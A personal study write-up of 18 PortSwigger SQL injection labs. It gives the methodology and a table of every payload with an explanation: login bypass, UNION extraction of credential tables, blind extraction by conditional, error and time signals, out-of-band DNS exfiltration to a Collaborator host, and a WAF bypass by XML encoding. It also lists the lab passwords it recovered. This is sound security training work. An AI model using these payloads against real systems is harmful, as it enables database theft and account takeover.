# SQL Injection

**Status: Complete — 18/18 PortSwigger labs, plus the full DVWA Low/Medium/High progression**

## Methodology

SQL injection labs generally fall into three families, worked roughly in this order of difficulty:

1. **UNION-based** — the response visibly reflects query output, so you can `UNION SELECT` your own data into the page directly.
2. **Blind** — no visible output, so you infer data bit-by-bit via conditional responses, conditional errors, or time delays.
3. **Out-of-band (OAST)** — even blind techniques give no signal, so you exfiltrate data via a side channel (DNS/HTTP) to Burp Collaborator.

## UNION attacks (10/10 labs)

The standard workflow for any UNION injection:

1. **Determine the number of columns** the original query returns — `ORDER BY 1,2,3...` until an error, or `UNION SELECT NULL,NULL,...` incrementing until it stops erroring.
2. **Find which columns reflect into the response** — swap each `NULL` for a marker string one at a time.
3. **Determine the database type** — version/banner queries differ per engine (see the cross-DB cheat sheet in [`notes/sql-injection-cheatsheet.md`](../../notes/sql-injection-cheatsheet.md)).
4. **Extract real data** — swap the reflecting column(s) for the real query, e.g. `UNION SELECT username, password FROM users`.

Key lessons that generalized across labs:
- A UNION attack can fail for reasons **other than wrong column count** — a data type mismatch (injecting a number into a text column, or vice versa) produces the same "didn't work" signal. If column-count guessing isn't resolving it, try a string literal instead of a number/NULL.
- Don't assume a quote-break is always needed — some fields are concatenated into SQL as a bare number/expression. Try `value AND 1=1` / `value AND 1=2` without any quote first.

## Blind SQL injection (7/7 labs)

| Technique | Signal used |
|---|---|
| Conditional responses | A visible difference in the page (e.g. "Welcome back" vs nothing) between a true and false condition |
| Conditional errors | A forced DB error (e.g. divide-by-zero inside a `CASE WHEN`) only on the true branch |
| Visible error-based | The error message itself leaks data (e.g. via `CAST` failing on extracted data) |
| Time delays | `pg_sleep()`/`WAITFOR DELAY`/`SLEEP()` only on the true branch, measured via response time |
| Time delays + info retrieval | Same, but bit-by-bit extracting a real value |
| Out-of-band interaction | A forced DNS lookup (e.g. via an XXE-like subquery) to Burp Collaborator, fired regardless of any visible response |
| Out-of-band exfiltration | The extracted data itself becomes **part of the DNS hostname** that gets looked up, e.g. via Oracle's `||` string concatenation building `<data>.<collaborator-id>.oastify.com` |

Core lesson: **sanity-check your oracle before trusting it.** Before relying on any blind signal, test it once with an obviously-true condition first to confirm the technique actually works — a silently-failing payload can look exactly like a legitimate "false" result.

## Filter bypass (1/1 lab)

**"SQL injection with filter bypass via XML encoding"** — a WAF blocked SQL keywords directly, bypassed using Burp's Hackvertor extension to XML-entity-encode the payload (`dec_entities` tag). Combined with: bare numeric injection (no quote-break needed), recognizing a UNION failure as a data-type mismatch (not column count) rather than a wrong-column-count, and the final working payload:

```sql
1 UNION SELECT username || '~' || password FROM users
```

**Lesson for manual WAF-bypass encoding:** use a dedicated tool (Hackvertor) instead of hand-typing XML/HTML entities — hand-encoding is slow and error-prone.

## Cheat sheet

See [`notes/sql-injection-cheatsheet.md`](../../notes/sql-injection-cheatsheet.md) for the cross-database syntax reference (comments, string concatenation, schema metadata tables, time-delay functions, forced-error tricks) covering MySQL, Oracle, PostgreSQL, and MSSQL.

## Lab-by-lab: every payload and why it worked

### Basic / UNION family

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 1 | SQL injection vulnerability in WHERE clause allowing retrieval of hidden data | `' OR 1=1--` in the filter parameter | The injected `OR 1=1` condition is always true, so the `WHERE` clause stops filtering at all — every row (including hidden/unreleased items) comes back. |
| 2 | SQL injection vulnerability allowing login bypass | Username: `administrator'--` | The trailing `--` comments out the rest of the query, including the `AND password = '...'` check — the password is never actually compared. |
| 3 | SQL injection UNION attack, determining the number of columns | `' ORDER BY 1--`, `' ORDER BY 2--`, ... until an error | `ORDER BY N` errors once `N` exceeds the real column count — the first error tells you exactly how many columns the query returns. |
| 4 | SQL injection UNION attack, finding a column containing text | `' UNION SELECT 'a',NULL,NULL--` (cycling the string through each position) | Non-text columns error on a string literal — whichever position *doesn't* error (and reflects `'a'` into the page) is a text column you can use to exfiltrate data. |
| 5 | SQL injection UNION attack, retrieving data from other tables | `' UNION SELECT username, password FROM users--` | With the right column count and a known-text column in hand, a UNION can pull rows from any table the DB user can read — not just the one the original query targeted. |
| 6 | SQL injection UNION attack, retrieving multiple values in a single column | `' UNION SELECT NULL, username \|\| '~' \|\| password FROM users--` | When only *one* column actually reflects into the response, concatenating two values together with a separator still gets both fields out in a single response. |
| 7 | SQL injection attack, querying the database type and version (Oracle) | `' UNION SELECT banner, NULL FROM v$version--` | Oracle requires every `SELECT` to have a `FROM` — `v$version` is Oracle's own system view holding the version/banner string. |
| 8 | SQL injection attack, querying the database type and version (MySQL/MSSQL) | `' UNION SELECT @@version, NULL--` | MySQL and MSSQL both expose the version through the `@@version` global variable — no `FROM` clause needed, unlike Oracle. |
| 9 | SQL injection attack, listing the database contents (non-Oracle) | `' UNION SELECT table_name, NULL FROM information_schema.tables--`, then `... FROM information_schema.columns WHERE table_name='users'--` | `information_schema` is a standard metadata schema on MySQL/MSSQL/PostgreSQL that lists every table and column — lets you map the schema before extracting anything. |
| 10 | SQL injection attack, listing the database contents (Oracle) | `' UNION SELECT table_name, NULL FROM all_tables--`, then `... FROM all_tab_columns WHERE table_name='USERS'--` | Oracle has no `information_schema` — its own data dictionary views (`all_tables`, `all_tab_columns`) serve the same purpose. |

### Blind SQL injection

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 11 | Blind SQL injection with conditional responses | Cookie: `TrackingId=x' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='g` (iterated char by char) | A true condition made "Welcome back" appear on the page; false made it disappear — the visible difference itself is the oracle, extracted one character at a time. Password recovered: `gxnfp9622e8h7jehgx03`. |
| 12 | Blind SQL injection with conditional errors | `' AND (SELECT CASE WHEN (condition) THEN 1 ELSE 1/0 END)--` (per candidate character) | A true condition evaluates `1` harmlessly; false forces a `1/0` division error — a `500` vs `200` response status became the oracle even with no visible content difference. Password: `19oelwn9hmvu38sy5tz2`. |
| 13 | Visible error-based SQL injection | `' AND CAST((SELECT password FROM users WHERE username='administrator') AS int)--` | Casting a string to an incompatible type makes the database's own error message embed the actual value it failed to cast — the data leaks straight into the error text. Password: `8h95erh6tj7ruwOlbq9v`. |
| 14 | Blind SQL injection with time delays | `'; SELECT CASE WHEN (condition) THEN pg_sleep(10) ELSE pg_sleep(0) END--` | With no visible or error-based signal at all, response time becomes the oracle: a 10-second delay means the condition was true. Password: `fcv8y7ectmiehlft77xn`. |
| 15 | Blind SQL injection with time delays and information retrieval | Same time-delay oracle, conditioned on `SUBSTRING(password,n,1) = 'c'` for each position/candidate | Extracts the actual value (not just true/false) purely from response timing, binary-searching through candidate characters per position. Password: `pys9dilh1z4gdmp2e028`. |
| 16 | Blind SQL injection with out-of-band interaction | Oracle XXE-style subquery forcing a DNS lookup to a Collaborator domain | When there's no visible, error, or timing signal at all, force the database itself to make an outbound network request you can observe independently via Burp Collaborator. |
| 17 | Blind SQL injection with out-of-band data exfiltration | `'\|\|(SELECT password FROM users WHERE username='administrator')\|\|'.COLLABORATOR-ID.oastify.com` via an Oracle network function | Concatenating the extracted value directly into the hostname being resolved means the DNS/HTTP interaction log *contains* the stolen data — no need to binary-search anything. Password: `rhjdb4lv53i29akc7e9w`. |

### Filter bypass

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 18 | SQL injection with filter bypass via XML encoding | `1 UNION SELECT username \|\| '~' \|\| password FROM users`, XML-entity-encoded character-by-character via Burp's Hackvertor (`dec_entities` tag) | The WAF pattern-matched SQL keywords in plaintext; XML-entity-encoding each character defeats that keyword match while the database still decodes and executes the real SQL underneath. Also required recognizing a UNION "failure" as a data-type mismatch (the `quantity` column is text, not numeric) rather than a wrong column count. Credentials recovered: `administrator` / `7603qhntjg2l37x2my2z`. |
